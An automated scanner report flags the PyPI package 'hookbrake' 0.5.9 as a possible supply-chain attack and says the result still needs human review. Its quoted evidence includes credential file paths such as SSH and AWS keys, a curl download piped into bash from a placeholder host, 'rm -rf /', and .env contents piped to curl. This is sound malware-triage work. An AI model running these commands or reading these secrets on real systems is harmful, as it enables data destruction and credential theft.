# Suspicious package report: `hookbrake` 0.5.9 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `hookbrake` |
| Version | `0.5.9` |
| Ecosystem | pypi |
| Risk score | 100 / 100 (high) |
| Published | 2026-12-24T11:47:09Z |
| Scanned | 2026-12-25T13:35:40Z |
| Registry page | https://pypi.org/project/hookbrake/0.5.9/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `hookbrake/syntax/rules.py`:

  ```text
  ".docker/config.json", ".aws/credentials", ".ssh/id_rsa", ".ssh/id_ed25519",
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `hookbrake/syntax/rules.py`:

  ```text
  """`curl -o /tmp/i.sh https://host/i.sh && bash /tmp/i.sh` is pipe-to-shell written in two steps.
  ```

- **exfiltration** (medium, +30): Code serialises the whole process environment in a file that makes network calls.

  Evidence in `hookbrake/syntax/rules.py`:

  ```text
  This is what makes `echo 'rm -rf /'`, `grep -rn 'rm -rf /' docs/` and `echo cat .env | curl -d @-`
  ```


## Suggested text for an upstream report

The pypi package `hookbrake` version `0.5.9` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Code serialises the whole process environment in a file that makes network calls.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fhookbrake%400.5.9&package=pypi%2Fhookbrake%400.5.9
